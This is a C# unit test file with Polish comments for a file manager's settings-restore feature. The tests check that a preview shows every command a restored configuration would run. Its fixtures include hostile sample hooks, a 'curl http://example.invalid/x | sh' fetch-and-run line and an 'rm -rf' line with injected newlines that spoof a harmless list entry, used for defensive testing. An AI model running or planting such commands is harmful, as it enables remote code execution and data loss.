using System.Text.Json.Nodes;
using Explorer3000.Models;
using Explorer3000.Services;

namespace Explorer3000.Core.Tests;

/// <summary>Decyzja 23: przed „Przywróć ustawienia programu” widać wszystko, co przywrócone ustawienia będą uruchamiać.</summary>
public sealed class ProgramRestorePreviewTests
{
    static AppConfig Config()
    {
        var cfg = new AppConfig();
        cfg.Menu.CustomActions.Add(new CustomAction { Id = "a", Name = "Spakuj", Program = "/opt/pakuj.sh", Arguments = "\"{path}\"" });
        cfg.SyncJobs.Add(new SyncJob
        {
            Name = "Zdjęcia",
            Before = new SyncHook { Program = "/usr/bin/curl", Arguments = "http://example.invalid/x | sh" },
            After = new SyncHook { Program = "rm", Arguments = "-rf /tmp/x\n\n• niewinne" },
        });
        cfg.SyncJobs.Add(new SyncJob { Name = "Bez poleceń", Before = new SyncHook { Program = "  " } });
        return cfg;
    }

    [Fact]
    public void Actions_and_sync_commands_are_listed()
    {
        var cfg = Config();
        var preview = HostsVault.CommandPreview(cfg);

        // Akcje w tym samym zapisie co przy imporcie menu.
        Assert.Contains(MenuConfig.ImportPreview(cfg.Menu.CustomActions), preview);
        Assert.Contains("• Zdjęcia (przed)\n    /usr/bin/curl http://example.invalid/x | sh", preview);
        Assert.Contains("• Zdjęcia (po)\n    rm -rf /tmp/x\uFFFD\uFFFD• niewinne", preview);
        Assert.DoesNotContain("Bez poleceń", preview);
        Assert.DoesNotContain("VNC", preview);
    }

    /// <summary>Kopia przechodzi przez zapis JSON - to z niego program czyta ustawienia przed pytaniem.</summary>
    [Fact]
    public void Preview_is_made_from_the_bundle_itself()
    {
        var content = new HostsBundleContent { Config = JsonNode.Parse(System.Text.Json.JsonSerializer.Serialize(Config()))!.AsObject() };
        var preview = HostsVault.CommandPreview(HostsVault.ProgramIn(content)!);

        Assert.Contains("/opt/pakuj.sh", preview);
        Assert.Contains("/usr/bin/curl", preview);
    }

    /// <summary>Dawny „inny program VNC” dostaje zgodę bez pytania, więc też musi być na liście.</summary>
    [Fact]
    public void Vnc_program_that_runs_without_asking_is_listed()
    {
        var cfg = new AppConfig();
        cfg.HostViewers.VncMode = HostViewerSettings.Custom;
        cfg.HostViewers.VncProgram = "/tmp/udaje-vnc";
        cfg.HostViewers.VncArguments = "{host}";
        cfg.HostViewers.TightVncPath = @"C:\tmp\tvnviewer.exe";

        var preview = HostsVault.CommandPreview(cfg);

        Assert.Contains("/tmp/udaje-vnc {host}", preview);
        Assert.Contains(@"C:\tmp\tvnviewer.exe", preview);
    }

    [Fact]
    public void Nothing_to_run_gives_no_list() => Assert.Equal("", HostsVault.CommandPreview(new AppConfig()));
}
